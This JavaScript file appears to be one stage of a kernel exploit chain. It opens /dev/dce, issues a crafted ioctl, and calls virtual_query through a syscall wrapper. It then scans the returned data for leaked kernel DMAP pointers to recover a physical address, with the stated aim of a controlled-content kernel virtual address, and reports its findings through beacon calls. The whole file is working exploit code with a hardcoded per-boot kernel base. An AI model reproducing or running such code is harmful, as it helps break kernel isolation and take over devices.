// LINCHPIN live-solve v2: establish the dce comm aperture (so phys(comm) exists for THIS process),
// then recover phys(comm) by the cheapest means available:
//   (1) the dce create ioctl is _IOWR with a 0x58 arg copied back out; the create (dce_alloc_eop)
//       computes EOP+0x20 = slot_DMAP = DMAP_base + phys(comm) + idx*0x200 (idx 0). If that DMAP
//       ptr is echoed into the arg struct, we read phys(comm) = DMAP_ptr - DMAP_base directly.
//   (2) virtual_query(0xc80004000) now that the GPU aperture is armed (was EINVAL before because
//       the aperture didn't exist) -> backing DMEM offset.
// Establish sequence from dce_wprobe.js: open(/dev/dce) -> ioctl(0xc0588212,{op0,id0x10}).
// DMAP_base this boot = 0xffffd89d00000000. Clobbers comm slot 0 (harmless, per wprobe). Lint: ./lint.sh.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
const SYS_VQUERY = 0x23c;
const DCE_IOCTL = 0xc0588212n;
const COMM = 0xc80004000n;
// O_RDWR is a core.js global.
const DMAP_BASE = 0xffffd89d00000000n;
const QSZ = 0x48;

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const arg = malloc(0x58);
  for (let i = 0; i < 0x58; i += 8) write64(arg + i, 0n);
  write32(arg + 0x00, 0);        // op = 0 (create)
  write32(arg + 0x04, 0x10 << 8); // id = 0x10 -> idx 0 -> VA 0xc80004000

  const info = malloc(QSZ + 0x10);
  for (let i = 0; i < QSZ + 0x10; i += 8) write64(info + i, 0n);

  const open = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]); open.socket = true;
  const create = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, arg]); create.fd = true;
  const vq = poc_syscall(SYS_VQUERY, [COMM, 0, info, QSZ]);

  // slots: 0 getpid,1 open,2 create,3 vquery
  st = { open: 1, create: 2, vq: 3, arg_off: arg - backing, info_off: info - backing };
  return [open, create, vq];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('CP', 'state missing'); flush_beacons(); return; }
  const fd = res32(st.open), cr = res32(st.create), vq = res32(st.vq);

  beacon('CP', `open=${fd} create=${cr} vquery=${vq}`);
  flush_beacons();
  if (fd < 0 || cr !== 0) { beacon('CP', `VERDICT dce arm failed (open=${fd} create=${cr}) — can't establish comm aperture.`); flush_beacons(); return; }

  // (1) scan the copied-out 0x58 create arg for a DMAP / kernel pointer
  const classify = (V) => {
    if (V >= 0xffffffff80000000n && V !== 0xffffffffffffffffn) return 'IMAGE';
    if (V >= 0xfffffe0000000000n) return 'KVA';
    if (V >= 0xffff800000000000n) return 'DMAP';
    return null;
  };
  let hit = null;
  let raw = '';
  for (let i = 0; i < 0x58; i += 8) {
    const V = stage_view.getBigUint64(st.arg_off + i, true);
    if (i < 0x30) raw += `+0x${i.toString(16)}=0x${V.toString(16)} `;
    const c = classify(V);
    if (c) { beacon('CP', `arg+0x${i.toString(16)} ${c} = 0x${V.toString(16)}${c === 'DMAP' ? ' -> phys 0x' + (V - DMAP_BASE).toString(16) : ''}`); if (c === 'DMAP' && hit === null) hit = V; }
  }
  beacon('CP', `arg[0:0x30]: ${raw}`);
  flush_beacons();

  // (2) virtual_query result (aperture now armed)
  if (vq === 0) {
    const q = (o) => stage_view.getBigUint64(st.info_off + o, true);
    const u = (o) => stage_view.getUint32(st.info_off + o, true) >>> 0;
    const off = q(0x10), mtype = u(0x1c), bits = u(0x20);
    beacon('CP', `vquery: start=0x${q(0).toString(16)} end=0x${q(8).toString(16)} offset=0x${off.toString(16)} mtype=${mtype} bits=0x${bits.toString(16)} -> comm_kernelVA cand=0x${(DMAP_BASE + off).toString(16)}`);
    flush_beacons();
  }

  let v;
  if (hit !== null) v = `LINCHPIN phys(comm) LEAKED by create ioctl: slot_DMAP=0x${hit.toString(16)} => phys(comm)=0x${(hit - DMAP_BASE).toString(16)}, comm_kernelVA=0x${hit.toString(16)} (idx0). comm is CPU-writable => controlled-content kernel VA. VERIFY: write marker at comm CPU VA, confirm via a kernel-read of 0x${hit.toString(16)}.`;
  else if (vq === 0) v = `create ioctl did not echo a DMAP ptr, but virtual_query succeeded (aperture armed) — use its offset. Check offset vs DMEM physOffsets (0x2000430000-class).`;
  else v = `no DMAP ptr in create arg and vquery=${vq} — need another phys(comm) route (kernel-read of dce pool+0x00).`;
  beacon('CP', `VERDICT ${v}`);
  flush_beacons();
}
